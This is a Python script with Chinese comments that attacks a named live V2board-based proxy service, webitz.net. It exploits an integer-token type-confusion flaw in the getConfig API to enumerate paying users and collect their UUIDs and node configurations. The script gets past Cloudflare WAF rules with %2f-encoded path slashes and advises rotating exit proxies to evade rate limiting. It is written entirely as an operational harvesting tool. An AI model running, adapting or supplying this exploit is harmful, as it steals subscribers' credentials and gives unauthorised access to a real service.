#!/usr/bin/env python3
"""bitznet (webitz.net / V2board 1.7.4) 付费 uuid 枚举 —— 整数 token 类型混淆 + WAF 绕过

原理: GET /api/v1/client/app/getConfig  带 JSON body {"token": <int>}
      V2board 1.7.4 的 Client 中间件 `User::where('token', $token)->first()` 把 varchar token 和 int 比较
      → MySQL 隐式转数字, '155159xxxx' 被 cast 成 155159 → 整数 N 命中十进制前缀为 N 的真实 token。

WAF 绕过: 普通路径 /api/v1/client/... 被 Cloudflare 规则 403 (1890 字节中文拒绝页);
      把路径里的斜杠 URL 编码成 %2f ( /api/v1%2fclient%2fapp%2fgetConfig ) 即可穿过 WAF 到达 app
      (app 对无命中返回 403 + 35 字节 JSON {"message":"token is error"})。
      注意 Cloudflare 对单 IP 约 40 次后会 429 挑战 → 需按节点轮换出口 (见 README)。

用法:
  python3 harvest.py 10000 1000000 --threads 40 --proxy http://127.0.0.1:17990
  BZ_BASE=https://sec.webitz.net BZ_OUT=results/part1.jsonl python3 harvest.py 10000 340000

环境变量:
  BZ_BASE    默认 https://sec.webitz.net
  BZ_OUT     输出 jsonl (默认 results/paid_<start>_<end>.jsonl), 进度 <out>.prog
  BZ_THREADS 默认 40
  BZ_PROXY   默认空(直连); 如 http://127.0.0.1:17990
  BZ_WAF_MAX 连续 WAF 403 (1890 页) 熔断阈值, 默认 30
  BZ_429_MAX 连续 429 (CF 挑战) 熔断阈值, 默认 30
  BZ_ENCODED 默认 1 (用 %2f 绕过路径); 0 = 用原始路径

输出每行: {"i": 155159, "uuid": "...", "nodes": 93, "len": 62000}
"""
import argparse
import json
import os
import re
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor

import requests
import urllib3

urllib3.disable_warnings()

UUID_RE = re.compile(r'[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}')
SHELL_LEN = 21759
PATH_PLAIN = '/api/v1/client/app/getConfig'
PATH_ENC = '/api/v1%2fclient%2fapp%2fgetConfig'

_lock = threading.Lock()
_c = {'waf': 0, 'c429': 0, 'app_err': 0, 'hit': 0, 'other': 0}


def one(i, base, proxy, path, timeout=10):
    proxies = {'http': proxy, 'https': proxy} if proxy else None
    try:
        r = requests.get(base.rstrip('/') + path,
                         headers={'User-Agent': 'clash.meta', 'Content-Type': 'application/json'},
                         data='{"token":%d}' % i, timeout=timeout, verify=False, proxies=proxies)
    except Exception:
        with _lock:
            _c['other'] += 1
        return None
    t = r.text or ''
    if r.status_code == 429 or 'Just a moment' in t:
        with _lock:
            _c['c429'] += 1
        return {'_kind': '429'}
    if r.status_code == 403 and 'token is error' in t:
        with _lock:
            _c['app_err'] += 1
        return None                      # 到 app 了, 这个整数没命中
    if r.status_code == 403 and ('访问拒绝' in t or len(t) > 1000):
        with _lock:
            _c['waf'] += 1
        return {'_kind': 'waf'}
    if len(t) > SHELL_LEN + 500 and 'server:' in t:
        u = UUID_RE.search(t)
        if u:
            with _lock:
                _c['hit'] += 1
            return {'i': i, 'uuid': u.group(0), 'nodes': t.count('server:'), 'len': len(t)}
    with _lock:
        _c['other'] += 1
    return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('start', type=int)
    ap.add_argument('end', type=int)
    ap.add_argument('--threads', type=int, default=int(os.environ.get('BZ_THREADS', '40')))
    ap.add_argument('--proxy', default=os.environ.get('BZ_PROXY', ''))
    ap.add_argument('--base', default=os.environ.get('BZ_BASE', 'https://sec.webitz.net'))
    ap.add_argument('--out', default=os.environ.get('BZ_OUT', ''))
    ap.add_argument('--waf-max', type=int, default=int(os.environ.get('BZ_WAF_MAX', '30')))
    ap.add_argument('--429-max', dest='c429_max', type=int, default=int(os.environ.get('BZ_429_MAX', '30')))
    ap.add_argument('--encoded', type=int, default=int(os.environ.get('BZ_ENCODED', '1')))
    args = ap.parse_args()

    path = PATH_ENC if args.encoded else PATH_PLAIN
    out = args.out or 'results/paid_%d_%d.jsonl' % (args.start, args.end)
    os.makedirs(os.path.dirname(os.path.abspath(out)), exist_ok=True)
    prog = out + '.prog'

    i = args.start
    if os.path.exists(prog):
        try:
            d = int(open(prog).read().strip())
            if args.start <= d < args.end:
                i = d
        except Exception:
            pass

    f = open(out, 'a')
    chunk = 200
    t0 = time.time()
    hits = 0
    aborted = False
    with ThreadPoolExecutor(max_workers=args.threads) as ex:
        while i < args.end:
            hi = min(i + chunk, args.end)
            for x in ex.map(lambda k: one(k, args.base, args.proxy, path), range(i, hi)):
                if x and 'uuid' in x:
                    f.write(json.dumps(x) + '\n')
                    f.flush()
                    hits += 1
            i = hi
            open(prog, 'w').write(str(i))
            print('[%s] %d/%d hits=%d app_err=%d waf=%d 429=%d other=%d %.0fs' % (
                time.strftime('%H:%M:%S'), i, args.end, hits, _c['app_err'], _c['waf'], _c['c429'],
                _c['other'], time.time() - t0), flush=True)
            if _c['waf'] >= args.waf_max:
                print('WAF 403 >= %d (路径没绕过? 试试 BZ_ENCODED=1)', args.waf_max, flush=True)
                aborted = True
                break
            if _c['c429'] >= args.c429_max:
                print('Cloudflare 429 挑战 >= %d —— 这个出口被限了, 换节点/代理再来', args.c429_max, flush=True)
                aborted = True
                break
    f.close()
    print('DONE start=%d end=%d hits=%d %s elapsed=%.0fs' % (
        args.start, args.end, hits, _c, time.time() - t0), flush=True)
    sys.exit(2 if aborted else 0)


if __name__ == '__main__':
    main()
